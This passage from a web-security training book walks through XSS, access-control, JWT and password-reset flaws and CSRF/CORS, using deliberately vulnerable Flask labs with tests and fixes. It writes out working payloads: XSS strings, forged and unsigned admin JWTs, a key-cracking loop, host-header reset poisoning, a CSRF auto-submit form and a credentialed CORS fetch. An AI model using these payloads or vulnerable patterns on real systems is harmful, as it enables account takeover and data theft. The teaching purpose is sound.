            # FIX 2 (defence in depth): a strict Content Security Policy.
            resp.headers["Content-Security-Policy"] = (
                "default-src 'self'; script-src 'self'; object-src 'none'; "
                "base-uri 'none'; frame-ancestors 'none'")
            return resp
        # VULNERABLE: HTML built by string concatenation, no encoding.
        items = "".join(f"<li>{c}</li>" for c in comments)
        html = ("<!doctype html><title>Guestbook</title>"
                f'<form action="/search"><input name="q" value="{q}"><button>Search</button></form>'
                f"<p>You searched for: {q}</p><ul>{items}</ul>")
        return make_response(html)

    @app.get("/search")
    def search():
        return render(request.args.get("q", ""))

    @app.post("/comment")
    def comment():
        comments.append(request.form.get("text", ""))
        return redirect("/search")

    return app
```

```python
from labs.xss import create_app

PAYLOAD = "<script>alert(document.domain)</script>"


def test_reflected_xss_in_html_body():
    vulnerable = create_app(secure=False).test_client()
    assert PAYLOAD.encode() in vulnerable.get("/search", query_string={"q": PAYLOAD}).data

    fixed = create_app(secure=True).test_client()
    body = fixed.get("/search", query_string={"q": PAYLOAD}).data
    assert PAYLOAD.encode() not in body
    assert b"&lt;script&gt;alert(document.domain)&lt;/script&gt;" in body


def test_attribute_context_breakout():
    attr = '" autofocus onfocus="alert(1)'
    vulnerable = create_app(secure=False).test_client()
    assert b'value="" autofocus onfocus="alert(1)"' in vulnerable.get("/search", query_string={"q": attr}).data

    fixed = create_app(secure=True).test_client()
    body = fixed.get("/search", query_string={"q": attr}).data
    assert b"onfocus=\"alert" not in body
    assert b"&#34; autofocus onfocus=&#34;alert(1)" in body


def test_stored_xss_persists_for_every_visitor():
    vulnerable = create_app(secure=False).test_client()
    vulnerable.post("/comment", data={"text": "<img src=x onerror=alert(1)>"})
    # A different visitor (a fresh client with no cookies) loads the page.
    other_visitor = vulnerable.application.test_client()
    assert b"<img src=x onerror=alert(1)>" in other_visitor.get("/search").data

    fixed = create_app(secure=True).test_client()
    fixed.post("/comment", data={"text": "<img src=x onerror=alert(1)>"})
    assert b"&lt;img src=x onerror=alert(1)&gt;" in fixed.get("/search").data


def test_fixed_version_sends_csp():
    resp = create_app(secure=True).test_client().get("/search")
    assert "script-src 'self'" in resp.headers["Content-Security-Policy"]
```

The tests cover the main cases:

1. **HTML body.** The `<script>` payload comes back intact in the vulnerable page and as `&lt;script&gt;` in the fixed one.
2. **Attribute breakout.** The search box re-displays your query in its `value` attribute. A double quote closes the attribute and `autofocus onfocus` runs script without the user clicking anything. Jinja encodes `"` as `&#34;`, so the quote cannot close the attribute.
3. **Stored XSS.** A comment containing `<img src=x onerror=alert(1)>` is served to a different client later, showing how one stored payload hits every visitor.
4. **CSP.** The fixed version sends a policy that allows scripts only from the site's own origin and bans inline handlers. Even if an encoding bug slipped through, the browser would refuse to run an injected `onerror` attribute.

Run `python run_lab.py xss`, open `http://127.0.0.1:5000/search?q=<img src=x onerror=alert(document.domain)>` in Burp's browser and watch the alert. Then run it with `--secure` and repeat.

### 8.6 Practice targets

- **Juice Shop:** the "DOM XSS" challenge gives you its payload, `` <iframe src="javascript:alert(`xss`)"> ``, and asks you to find where the search feature puts it into the page. Later challenges involve stored XSS through the API, bypassing input sanitisation, and a CSP.
- **DVWA:** XSS (Reflected), XSS (Stored) and XSS (DOM) pages. At Medium, the reflected page removes `<script>` but nothing else; at High it uses a regular expression against `<script` with any letters in between. Both fall to an event handler on another tag. The CSP Bypass page shows how a policy that allows a third-party host can be abused.
- **Web Security Academy:** the cross-site scripting topic covers every context in Section 8.3, DOM XSS with DOM Invader, exploitation (stealing cookies, capturing passwords) and CSP bypasses ([XSS labs](https://portswigger.net/web-security/cross-site-scripting)).

### 8.7 The fix: encode on output, then add layers

1. **Encode for the context, at the point of output.** HTML-entity encode in HTML, attribute-encode in attributes, JavaScript-escape inside scripts, and validate URLs to allow only `http:` and `https:` schemes. Do it when you write the page, not when you store input, because the same data may later be used in a different context.
2. **Use frameworks that escape by default** and avoid their escape hatches. Jinja2 in Flask, Django templates, Razor, Thymeleaf, React, Angular and Vue all encode by default. Most XSS in modern apps comes from code that deliberately bypasses this.
3. **Sanitise when you must accept HTML.** For rich-text fields, run user HTML through a maintained sanitiser such as DOMPurify that removes scripts and event handlers, and keep it up to date.
4. **Use safe DOM APIs** in front-end code: `textContent` instead of `innerHTML`, `setAttribute` for known-safe attributes, no `eval`.
5. **Deploy a strict Content Security Policy.** A nonce-based or hash-based policy that blocks inline scripts turns most XSS into a non-event ([MDN: CSP](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP)). Trusted Types, where supported, make dangerous DOM sinks reject plain strings.
6. **Set `HttpOnly` on session cookies.** It does not stop XSS, but it stops the script stealing the cookie itself.

The OWASP Cross Site Scripting Prevention Cheat Sheet gives the encoding rules for each context ([OWASP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)).

### 8.8 Exercises

1. Add a third context to the vulnerable lab: echo `q` inside `<script>var q = '...';</script>`. Write a payload that runs `alert(1)`, then fix it with `json.dumps` plus escaping of `</`.
2. The fixed lab's CSP contains `script-src 'self'`. Explain why the stored `<img onerror>` payload would not run under it even if escaping failed.
3. A developer filters input by removing the string `<script>`. Give two payloads that still execute in the HTML body context.
4. For the DOM example in Section 8.4, which source and sink are involved, and why does `textContent` fix it?
5. Why is "encode on input before storing" worse than "encode on output"? Give an example where it breaks.

## Chapter 9: Broken access control

Broken access control means a user can do or see something their role should not allow. It has been number one in the OWASP Top 10 since the 2021 edition and is one of the most frequently reported flaws in bug bounty programs, because it needs no clever payload, only a changed ID or a request the interface never offered. Authentication answers "who are you?"; access control answers "are you allowed to do this, to this object, right now?", and must answer it on every request.

### 9.1 The shapes it takes

- **Insecure direct object references (IDOR).** The application takes an object identifier from the request (`/api/invoices/102`) and returns the object without checking that it belongs to the caller. API security calls the same flaw broken object level authorization, or BOLA (Chapter 16).
- **Horizontal escalation.** Acting on another user at your own privilege level: reading their messages, changing their address.
- **Vertical escalation.** Gaining a higher role: reaching admin functions as a normal user.
- **Missing function-level checks.** The admin page hides its link from normal users but never checks their role when the request arrives.
- **Mass assignment.** The server copies every field from a request body into a database record, so a user can set fields they should not, such as `role`, `is_verified` or `balance`.
- **Trusting the client for decisions.** Checks based on a cookie like `admin=false`, a hidden field, the `Referer` header or a front-end route guard.
- **Step skipping.** A multi-step process (checkout, approval, password change) checks permissions on step one but not on the final request.
- **Path traversal**, which reaches files rather than records, is covered in Chapter 13.

### 9.2 How to test

Access control testing is methodical rather than clever:

1. **Create at least two accounts per role**: user A and user B, and an admin if you can.
2. **Browse as the most privileged account**, capturing every request in Burp. This builds a list of everything the application can do.
3. **Replay each request with a less privileged session.** Swap the cookie or `Authorization` header for user B's or an anonymous session's. Compare the responses. The Autorize extension automates this replay as you browse.
4. **Change identifiers.** For every ID in a path, query, body or header, substitute one belonging to user B. Try sequential numbers, IDs from elsewhere in the app, and IDs in other formats the app accepts.
5. **Change methods and paths.** If `POST /api/users/5/delete` is blocked, try `DELETE /api/users/5`. Try `/admin` and `/ADMIN/`, and older API versions such as `/api/v1/` when the app uses `/api/v2/`.
6. **Add fields.** Send `"role": "admin"` or `"isAdmin": true` in profile updates and registration. Look at what fields the API returns for clues about what it might accept.

Unguessable identifiers such as random UUIDs make IDOR harder to exploit but do not fix it, because IDs leak through URLs, shared links, logs and other API responses. A missing check is a finding even when the ID is hard to guess, though programs may rate its severity lower.

### 9.3 Lab: IDOR, a hidden admin endpoint and mass assignment

The Chapter 9 lab authenticates users by bearer token and offers three endpoints. The vulnerable version authenticates every request but authorizes none of them.

```python
"""Chapter 9 lab: IDOR, missing function-level checks and mass assignment."""
from flask import Flask, abort, g, jsonify, request

USERS = {
    "token-alice": {"id": 1, "name": "alice", "role": "user"},
    "token-bob": {"id": 2, "name": "bob", "role": "user"},
    "token-admin": {"id": 3, "name": "admin", "role": "admin"},
}
INVOICES = {
    101: {"id": 101, "owner_id": 1, "total": 40.00},
    102: {"id": 102, "owner_id": 2, "total": 980.00},
}
EDITABLE_PROFILE_FIELDS = {"name"}


def create_app(secure: bool = False) -> Flask:
    app = Flask(__name__)
    users = {k: dict(v) for k, v in USERS.items()}  # per-app copy

    @app.before_request
    def authenticate():
        token = request.headers.get("Authorization", "").removeprefix("Bearer ")
        g.user = users.get(token)
        if g.user is None:
            abort(401)

    @app.get("/api/invoices/<int:invoice_id>")
    def get_invoice(invoice_id):
        invoice = INVOICES.get(invoice_id)
        if invoice is None:
            abort(404)
        # FIX: object-level authorization on every request for an object.
        # Return 404, not 403, so outsiders cannot even learn which ids exist.
        if secure and invoice["owner_id"] != g.user["id"] and g.user["role"] != "admin":
            abort(404)
        return jsonify(invoice)

    @app.get("/api/admin/users")
    def list_users():
        # FIX: function-level authorization. The UI hiding the admin link is not a check.
        if secure and g.user["role"] != "admin":
            abort(403)
        return jsonify(sorted(u["name"] for u in users.values()))

    @app.patch("/api/me")
    def update_me():
        changes = request.get_json(force=True) or {}
        if secure:
            # FIX: an allowlist of fields a user may change.
            changes = {k: v for k, v in changes.items() if k in EDITABLE_PROFILE_FIELDS}
        # VULNERABLE when not secure: every field in the request is copied, role included.
        g.user.update(changes)
        return jsonify(g.user)

    return app
```

```python
from labs.access import create_app

ALICE = {"Authorization": "Bearer token-alice"}


def test_idor_reads_another_users_invoice():
    vulnerable = create_app(secure=False).test_client()
    assert vulnerable.get("/api/invoices/102", headers=ALICE).get_json()["owner_id"] == 2

    fixed = create_app(secure=True).test_client()
    assert fixed.get("/api/invoices/101", headers=ALICE).status_code == 200
    assert fixed.get("/api/invoices/102", headers=ALICE).status_code == 404


def test_hidden_admin_endpoint_is_reachable_by_a_normal_user():
    vulnerable = create_app(secure=False).test_client()
    assert vulnerable.get("/api/admin/users", headers=ALICE).status_code == 200

    fixed = create_app(secure=True).test_client()
    assert fixed.get("/api/admin/users", headers=ALICE).status_code == 403
    assert fixed.get("/api/admin/users",
                     headers={"Authorization": "Bearer token-admin"}).status_code == 200


def test_mass_assignment_promotes_to_admin():
    vulnerable = create_app(secure=False).test_client()
    me = vulnerable.patch("/api/me", json={"name": "alice", "role": "admin"}, headers=ALICE).get_json()
    assert me["role"] == "admin"
    assert vulnerable.get("/api/admin/users", headers=ALICE).status_code == 200

    fixed = create_app(secure=True).test_client()
    me = fixed.patch("/api/me", json={"name": "Alice A.", "role": "admin"}, headers=ALICE).get_json()
    assert me == {"id": 1, "name": "Alice A.", "role": "user"}


def test_unauthenticated_requests_are_rejected():
    for secure in (False, True):
        assert create_app(secure).test_client().get("/api/invoices/101").status_code == 401
```

What happens in each test:

1. **IDOR.** Alice fetches invoice 102, which belongs to Bob. The fixed version checks ownership and answers `404`, so Alice cannot even tell whether invoice 102 exists.
2. **Function-level access.** `/api/admin/users` is never linked in a normal user's interface, but the vulnerable version serves it to anyone logged in. The fix checks the role on the server.
3. **Mass assignment.** Alice sends `{"role": "admin"}` with her profile update and the vulnerable version copies it in, after which the admin endpoint opens to her. The fix applies an allowlist of editable fields and silently drops the rest.

To try them in Burp, run `python run_lab.py access` and send requests with the header `Authorization: Bearer token-alice`.

### 9.4 Practice targets

- **Juice Shop:** several challenges are pure access control. The "View Basket" challenge asks you to view another user's shopping basket; look at how the front end tells the API which basket to load. "Admin Section" asks you to reach the administration page, whose route is in the JavaScript. Other challenges ask you to post feedback or a review in another user's name, which comes down to a user ID field the server trusts.
- **DVWA:** recent versions include an Authorisation Bypass module, in which a low-privileged user must reach data meant only for the administrator.
- **Web Security Academy:** the access control topic covers unprotected functionality, parameter-based and URL-based controls, IDOR, multi-step processes and `Referer`-based checks ([access control labs](https://portswigger.net/web-security/access-control)).

### 9.5 The fix: deny by default, check every object

1. **Enforce access control on the server, on every request.** Front-end checks are user experience, not security.
2. **Deny by default.** New endpoints should require an explicit permission to be reachable. A framework-level decorator or middleware that every route must declare makes forgetting visible.
3. **Scope data access to the caller.** The most reliable IDOR fix is in the query itself: `SELECT * FROM invoices WHERE id = ? AND owner_id = ?`. Code that fetches by ID and checks afterwards is easier to get wrong.
4. **Centralise the policy.** Put "who may do what to which object" in one place, so a rule change does not need edits in fifty handlers. Libraries and services such as Casbin, Open Policy Agent or a framework's own permission system help at scale.
5. **Bind explicitly.** Use allowlists or dedicated input models (data transfer objects) for what a request may change, never a blanket copy into the database model.
6. **Test authorization automatically.** For each endpoint, write tests that call it as every role and as a different owner and assert the expected answer, exactly as the lab's tests do. These tests catch regressions that manual review misses.
7. **Log and alert** on access control failures; a burst of `403`s from one account is someone probing.

The OWASP Authorization Cheat Sheet expands on these principles ([OWASP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html)).

### 9.6 Exercises

1. Add an endpoint `DELETE /api/invoices/<id>` to the lab, first vulnerable, then fixed. Write two tests: Alice cannot delete Bob's invoice, and Bob can delete his own.
2. Rewrite the fixed `get_invoice` so the ownership check happens in the data lookup itself, as Section 9.5 point 3 recommends.
3. The fixed version answers `404` for another user's invoice but `403` for the admin endpoint. Explain the reasoning behind each choice.
4. A mobile app's API uses random UUIDs for order IDs and a security team says IDOR is therefore impossible. Name three ways a UUID might leak to an attacker.
5. In Juice Shop, solve "View Basket" and write down the request you changed, as you would for a report.

## Chapter 10: Authentication and session flaws

Authentication proves who a user is; session management remembers it across requests. Flaws in either let an attacker become someone else without needing their password. Authentication Failures is A07 in the OWASP Top 10:2025. This chapter covers logins, password resets, multi-factor authentication, session cookies and JSON Web Tokens.

### 10.1 Logins: enumeration, guessing and stuffing

**Username enumeration** happens when the application reveals whether an account exists: different messages ("no such user" versus "wrong password"), different status codes, different response lengths or response times, or a registration form that says "email already taken". Enumeration turns guessing into a targeted attack. Use the same message, status and timing for every failure, and accept that registration flows may need a softer approach, such as emailing the address instead of answering on screen.

**Brute force and credential stuffing.** Attackers guess common passwords, or replay username and password pairs leaked from other sites, because people reuse passwords. Defences work in layers: rate limiting per account and per source, progressive delays, CAPTCHAs after repeated failures, blocking known-breached passwords at registration, and above all multi-factor authentication. NIST's digital identity guidelines require checking new passwords against a blocklist of common and compromised values, forbid composition rules such as mandatory symbols, and favour length: at least 15 characters for a password used on its own ([NIST SP 800-63B](https://pages.nist.gov/800-63-4/sp800-63b.html)).

When you test rate limiting, keep it gentle and use your own account. A few dozen requests show whether a limit exists; thousands of requests against a real service risk locking out real users and breaching program rules.

**Password storage** is not directly testable from outside, but leaked hashes show up in other findings, such as the UNION attack in Chapter 6. Passwords should be stored with a slow, salted algorithm designed for the purpose: Argon2id, scrypt or bcrypt ([OWASP Password Storage Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html)). The fast SHA-256 hashes in the Chapter 6 lab are a deliberate shortcut, not a model.

### 10.2 Password reset flows

Password reset is a second login form that often gets less scrutiny than the first. Common flaws:

- **Predictable tokens**, built from the username, a timestamp or a weak random generator.
- **Tokens that never expire** or can be used more than once.
- **Host header poisoning.** The reset email's link is built from the request's `Host` header. An attacker requests a reset for the victim with `Host: attacker.example`, and the victim receives a genuine email whose link sends the token to the attacker's server when clicked.
- **Token leakage** through the `Referer` header when the reset page loads third-party resources, or through logs and analytics.
- **Account matching mistakes**, such as resetting the account for `victim@shop.example` when the request also contains a second email parameter.

### 10.3 Multi-factor authentication

Multi-factor authentication (MFA) is the strongest defence against stolen passwords, but implementations can still fail: the second step is skippable because the session is already marked as logged in after the password; one-time codes can be guessed because attempts are unlimited; the code check happens in front-end JavaScript; or the response to a wrong code can be edited from `"success": false` to `true` in Burp. Phishing-resistant methods such as passkeys (WebAuthn) are stronger than codes sent by text message.

### 10.4 Sessions

A session identifier is as good as a password while it lives. Check that:

- Session IDs are long and random. Burp Sequencer can test a sample.
- The application issues a **new** session ID at login. If it keeps the pre-login one, an attacker who planted a known ID in the victim's browser shares the victim's session afterwards. This is session fixation.
- Logout and password change invalidate the session on the server, not just in the browser.
- Sessions time out after inactivity and have an absolute maximum lifetime.
- Cookies carry `HttpOnly`, `Secure` and an appropriate `SameSite` value (Section 2.4).

### 10.5 JSON Web Tokens

A JSON Web Token (JWT) has three Base64url parts separated by dots: a header (`{"alg": "HS256", "typ": "JWT"}`), a payload of claims (`{"sub": "alice", "role": "user", "exp": 1798000000}`) and a signature ([RFC 7519](https://www.rfc-editor.org/rfc/rfc7519)). Anyone can read the payload; the signature is what stops anyone changing it. Every classic JWT attack is a way to make the server accept a payload the attacker changed:

1. **No verification at all.** The server decodes the token but never checks the signature. Change `role` to `admin` and it is accepted.
2. **`alg: none`.** The attacker sets the algorithm to `none` and drops the signature. Libraries that honour the token's own header accept it.
3. **Weak HMAC keys.** HS256 tokens signed with a guessable secret can be cracked offline: the attacker has a valid token and tries candidate keys until one reproduces the signature. Tools such as hashcat do this at billions of guesses per second.
4. **Algorithm confusion.** A server expecting RS256 (an RSA public and private key pair) is sent an HS256 token signed using the server's public key as the HMAC secret. Libraries that let the token choose the algorithm verify it with the public key and accept it.
5. **Header injection.** The `kid`, `jku` and `jwk` header parameters tell the server where to find the verification key. If the server trusts them, the attacker supplies their own key.

RFC 8725, the JWT best current practices, says to verify every token, pin the expected algorithms, and use strong keys ([RFC 8725](https://www.rfc-editor.org/rfc/rfc8725)).

### 10.6 Lab: forged tokens, a cracked key and a poisoned reset link

The Chapter 10 lab issues a JWT in a cookie at login and offers a password reset. The vulnerable version gets almost everything in this chapter wrong.

```python
"""Chapter 10 lab: JSON Web Token mistakes, weak reset tokens and brute force."""
import hashlib
import hmac
import secrets
import time

import jwt
from flask import Flask, abort, jsonify, make_response, request

WEAK_KEY = "secret1"                      # VULNERABLE: guessable signing key
STRONG_KEY = secrets.token_bytes(32)       # FIX: 256 random bits, kept out of the code
PASSWORDS = {"alice": "correct horse battery staple"}
CANONICAL_ORIGIN = "https://shop.example"  # FIX: links are built from config, not headers
MAX_FAILURES = 5


def create_app(secure: bool = False) -> Flask:
    app = Flask(__name__)
    key = STRONG_KEY if secure else WEAK_KEY
    failures: dict[str, int] = {}
    reset_tokens: dict[str, tuple[str, float]] = {}  # token hash -> (user, expiry)
    app.config["outbox"] = []                         # emails the lab would send

    @app.post("/login")
    def login():
        user = request.form.get("username", "")
        password = request.form.get("password", "")
        if secure and failures.get(user, 0) >= MAX_FAILURES:
            # FIX: throttle per account (real systems also throttle per IP and
            # add delays or CAPTCHAs rather than locking the owner out for good).
            return jsonify(error="too many attempts, try later"), 429
        expected = PASSWORDS.get(user)
        if expected is None or not hmac.compare_digest(expected, password):
            failures[user] = failures.get(user, 0) + 1
            return jsonify(error="invalid username or password"), 401
        failures.pop(user, None)
        token = jwt.encode({"sub": user, "role": "user", "exp": int(time.time()) + 900},
                           key, algorithm="HS256")
        resp = make_response(jsonify(ok=True))
        if secure:
            resp.set_cookie("session", token, httponly=True, secure=True, samesite="Lax")
        else:
            resp.set_cookie("session", token)  # VULNERABLE: readable by scripts, sent over HTTP
        return resp

    @app.get("/api/whoami")
    def whoami():
        token = request.cookies.get("session", "")
        try:
            if secure:
                # FIX: verify the signature with one pinned algorithm.
                claims = jwt.decode(token, key, algorithms=["HS256"])
            else:
                # VULNERABLE: decodes without checking the signature at all.
                claims = jwt.decode(token, options={"verify_signature": False})
        except jwt.PyJWTError:
            abort(401)
        return jsonify(user=claims["sub"], role=claims["role"])

    @app.post("/forgot")
    def forgot():
        user = request.form.get("username", "")
        if user not in PASSWORDS:
            return jsonify(ok=True)  # same answer either way: no account enumeration
        if secure:
            token = secrets.token_urlsafe(32)
            digest = hashlib.sha256(token.encode()).hexdigest()
            reset_tokens[digest] = (user, time.time() + 900)  # store a hash, expire in 15 min
            origin = CANONICAL_ORIGIN
        else:
            # VULNERABLE: predictable token, never expires, and the link uses the
            # attacker-controllable Host header.
            token = hashlib.md5(f"{user}{int(time.time())}".encode()).hexdigest()
            reset_tokens[token] = (user, float("inf"))
            origin = "https://" + request.host
        app.config["outbox"].append(f"To {user}: reset at {origin}/reset?token={token}")
        return jsonify(ok=True)

    @app.post("/reset")
    def reset():
        token = request.form.get("token", "")
        lookup = hashlib.sha256(token.encode()).hexdigest() if secure else token
        entry = reset_tokens.pop(lookup, None)  # single use
        if entry is None or entry[1] < time.time():
            return jsonify(error="invalid or expired token"), 400
        PASSWORDS[entry[0]] = request.form["new_password"]
        return jsonify(ok=True)

    return app
```

```python
import hashlib
import time

import jwt
import pytest

from labs import auth
from labs.auth import create_app


@pytest.fixture(autouse=True)
def reset_passwords():
    saved = dict(auth.PASSWORDS)
    yield
    auth.PASSWORDS.clear()
    auth.PASSWORDS.update(saved)


def login(client, password="correct horse battery staple"):
    return client.post("/login", data={"username": "alice", "password": password})


def forged_token(key="anything", alg="HS256"):
    return jwt.encode({"sub": "alice", "role": "admin", "exp": int(time.time()) + 60}, key, algorithm=alg)


def test_unverified_jwt_accepts_a_forged_admin_token():
    vulnerable = create_app(secure=False).test_client()
    vulnerable.set_cookie("session", forged_token(key="attacker-chosen-key-123456789012"))
    assert vulnerable.get("/api/whoami").get_json()["role"] == "admin"

    fixed = create_app(secure=True).test_client()
    fixed.set_cookie("session", forged_token(key="attacker-chosen-key-123456789012"))
    assert fixed.get("/api/whoami").status_code == 401


def test_alg_none_token_is_rejected_by_the_fix():
    none_token = jwt.encode({"sub": "alice", "role": "admin"}, None, algorithm="none")
    vulnerable = create_app(secure=False).test_client()
    vulnerable.set_cookie("session", none_token)
    assert vulnerable.get("/api/whoami").get_json()["role"] == "admin"

    fixed = create_app(secure=True).test_client()
    fixed.set_cookie("session", none_token)
    assert fixed.get("/api/whoami").status_code == 401


def crack_hs256(token, wordlist):
    """Offline dictionary attack on an HS256 key: try each word as the key."""
    for word in wordlist:
        try:
            jwt.decode(token, word, algorithms=["HS256"])
            return word
        except jwt.InvalidSignatureError:
            continue
    return None


def test_weak_signing_key_falls_to_a_dictionary():
    vulnerable = create_app(secure=False).test_client()
    login(vulnerable)
    token = vulnerable.get_cookie("session").value
    assert crack_hs256(token, ["password", "123456", "secret", "secret1"]) == "secret1"

    fixed = create_app(secure=True).test_client()
    login(fixed)
    assert crack_hs256(fixed.get_cookie("session").value, ["password", "secret", "secret1"]) is None


def test_cookie_flags():
    fixed = create_app(secure=True).test_client()
    header = login(fixed).headers["Set-Cookie"]
    assert "HttpOnly" in header and "Secure" in header and "SameSite=Lax" in header
    vulnerable = create_app(secure=False).test_client()
    assert "HttpOnly" not in login(vulnerable).headers["Set-Cookie"]


def test_brute_force_is_throttled_only_in_the_fix():
    vulnerable = create_app(secure=False).test_client()
    codes = [login(vulnerable, f"guess{i}").status_code for i in range(20)]
    assert set(codes) == {401}
    assert login(vulnerable).status_code == 200  # guess 21 still allowed

    fixed = create_app(secure=True).test_client()
    codes = [login(fixed, f"guess{i}").status_code for i in range(6)]
    assert codes[:5] == [401] * 5 and codes[5] == 429


def test_host_header_poisoning_sends_the_reset_link_to_the_attacker():
    vulnerable = create_app(secure=False)
    vulnerable.test_client().post("/forgot", data={"username": "alice"},
                                  headers={"Host": "attacker.example"})
    assert "https://attacker.example/reset?token=" in vulnerable.config["outbox"][0]

    fixed = create_app(secure=True)
    fixed.test_client().post("/forgot", data={"username": "alice"},
                             headers={"Host": "attacker.example"})
    assert fixed.config["outbox"][0].startswith("To alice: reset at https://shop.example/reset?token=")


def test_predictable_reset_token_can_be_computed():
    app = create_app(secure=False)
    client = app.test_client()
    started = int(time.time())
    client.post("/forgot", data={"username": "alice"})
    # The attacker never sees the email but tries every second around the request.
    for t in range(started - 2, started + 3):
        guess = hashlib.md5(f"alice{t}".encode()).hexdigest()
        resp = client.post("/reset", data={"token": guess, "new_password": "pwned"})
        if resp.status_code == 200:
            break
    assert auth.PASSWORDS["alice"] == "pwned"


def test_secure_reset_tokens_are_single_use():
    app = create_app(secure=True)
    client = app.test_client()
    client.post("/forgot", data={"username": "alice"})
    token = app.config["outbox"][0].split("token=")[1]
    assert client.post("/reset", data={"token": token, "new_password": "new-pass-1"}).status_code == 200
    assert client.post("/reset", data={"token": token, "new_password": "again"}).status_code == 400
```

Reading the tests in order:

1. **Unverified token.** The vulnerable `/api/whoami` decodes with `verify_signature` turned off, so a token signed with any key, here one the attacker chose, is accepted with `role: admin`.
2. **`alg: none`.** An unsigned token works against the vulnerable version for the same reason. The fixed version passes `algorithms=["HS256"]`, so the token cannot pick its own algorithm.
3. **Weak key.** `crack_hs256` tries each word in a tiny list as the HMAC key until one verifies. `secret1` falls on the fourth guess. PyJWT itself emits an `InsecureKeyLengthWarning` when you use a key that short, a hint worth listening to. The fixed version's 32 random bytes cannot be guessed.
4. **Cookie flags.** The fixed cookie is `HttpOnly`, `Secure` and `SameSite=Lax`.
5. **Brute force.** The vulnerable login lets an attacker guess forever; the fixed one answers `429 Too Many Requests` after five failures for that account.
6. **Host header poisoning.** The vulnerable reset link uses the request's `Host`, so the victim's email points to `attacker.example`. The fixed version builds links from a configured origin.
7. **Predictable reset token.** The vulnerable token is `md5(username + unix time)`. An attacker who requests a reset for Alice can compute the token by trying the few seconds around the request, then set Alice's password without ever seeing her email.
8. **Single use.** The fixed token works once, expires after 15 minutes, and is stored only as a hash, so a database leak does not expose live tokens.

### 10.7 Practice targets

- **Juice Shop:** includes challenges for logging in with a weak admin password, abusing the password reset security questions, and forging JWTs, both unsigned and signed with a weak or misused key. Look at the token in your browser's local storage after login.
- **DVWA:** the Brute Force page (see Section 4.4) and the Weak Session IDs page, which generates session values you can predict at each level before Impossible.
- **Web Security Academy:** the authentication topic (username enumeration, broken brute-force protection, 2FA logic flaws, password reset poisoning) and the JWT topic, which needs the JWT Editor extension ([authentication labs](https://portswigger.net/web-security/authentication), [JWT labs](https://portswigger.net/web-security/jwt)).

### 10.8 The fixes in summary

- Generic login and reset messages, rate limits per account and source, breached-password checks, and MFA.
- Slow, salted password hashing with Argon2id, scrypt or bcrypt.
- Reset tokens from a cryptographically secure generator (`secrets` in Python), single use, short-lived, stored hashed, and sent in links built from configuration.
- New session ID at login, server-side invalidation at logout, inactivity and absolute timeouts, and correct cookie flags.
- For JWTs: always verify, pin algorithms, use long random keys or asymmetric keys, never trust key-location headers from the token, keep expiry short, and consider whether a plain server-side session would be simpler. The OWASP Authentication and Session Management cheat sheets cover the rest ([OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)).

### 10.9 Exercises

1. Decode the JWT the lab issues (copy it from the cookie and paste it into Burp's Decoder or a JWT editor). Which claims does it contain, and which would an attacker most want to change?
2. The lab's login compares passwords with `hmac.compare_digest` rather than `==`. What timing problem does that avoid?
3. Write a test showing that the fixed lab rejects a token signed with the correct key but with the `exp` claim in the past.
4. Describe, step by step, how an attacker would use the host header poisoning flaw against a real user, and why the victim might click the link.
5. Explain algorithm confusion to a developer in three sentences, and name the one line of code that prevents it in PyJWT.

## Chapter 11: CSRF, CORS and clickjacking

Browsers attach cookies automatically, load content from many origins, and let pages frame other pages. Three families of flaws abuse that helpfulness to make a victim's browser act for an attacker: cross-site request forgery (CSRF), misconfigured cross-origin resource sharing (CORS), and clickjacking. All three need the victim to visit a page the attacker controls, and all three have clear, mostly header-based fixes.

### 11.1 Cross-site request forgery

In CSRF, a page on the attacker's site makes the victim's browser send a request to a site where the victim is logged in. The browser attaches the victim's session cookie, so the target sees an authenticated request and acts on it. The attacker cannot read the response; they only need the action to happen, such as changing the account's email address, which then lets them reset the password.

Three conditions make a request forgeable: the action matters, the session rides on cookies the browser sends automatically, and every parameter is predictable. A classic proof of concept is a self-submitting form:

```html
<!-- not run: proof-of-concept page for your own lab only -->
<html>
  <body>
    <form action="http://127.0.0.1:5000/account/email" method="POST">
      <input type="hidden" name="email" value="attacker@evil.example">
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```

### 11.2 How SameSite changed CSRF

The `SameSite` cookie attribute controls whether the browser sends a cookie on requests that start from another site. With `SameSite=Strict` it never does; with `Lax` it does only for top-level navigations using safe methods such as `GET`; with `None` (which requires `Secure`) it always does. Chrome began treating cookies with no `SameSite` attribute as `Lax` in 2020, which blocked the form above for many sites overnight ([Chromium](https://www.chromium.org/updates/same-site/)). Chrome kept one temporary exception: a cookie with no `SameSite` attribute that is less than two minutes old is still sent on top-level cross-site `POST` requests.

CSRF is not dead, though. Look for:

- Cookies explicitly set with `SameSite=None`, common where sites embed each other or use third-party sign-in.
- State-changing `GET` requests, which `Lax` still allows from a link.
- Browsers or embedded web views that do not apply the `Lax` default.
- Same-site attacks: `SameSite` treats all subdomains of a registrable domain as the same site, so an XSS flaw on `blog.shop.example` can forge requests to `shop.example`.
- Broken token checks: a token validated only when present (delete the parameter), a token not tied to the user's session (use your own), or a check only on `POST` (switch to `GET`).

### 11.3 CORS misconfiguration

The same-origin policy stops scripts reading other origins' responses. CORS lets a server relax that by answering with headers such as `Access-Control-Allow-Origin: https://partner.example` and, if cookies should be included, `Access-Control-Allow-Credentials: true` ([MDN: CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS)). If a server answers with the attacker's origin and allows credentials, a script on the attacker's page can read the victim's private data:

```javascript
// not run: proof-of-concept script for your own lab only
fetch("http://127.0.0.1:5000/api/account", { credentials: "include" })
  .then((r) => r.json())
  .then((data) => console.log("read from the victim's session:", data));
```

Test by sending requests with an `Origin` header in Repeater and reading the response headers. Common mistakes:

- **Reflecting any origin.** The server copies the request's `Origin` into `Access-Control-Allow-Origin`.
- **Trusting `null`.** Sandboxed iframes and some redirects send `Origin: null`, which an attacker can produce at will.
- **Broken matching.** A check that the origin *ends with* `shop.example` accepts `evilshop.example`; one that it *starts with* `https://shop.example` accepts `https://shop.example.evil.example`.
- **Trusting every subdomain**, so any XSS on any subdomain can read the API.

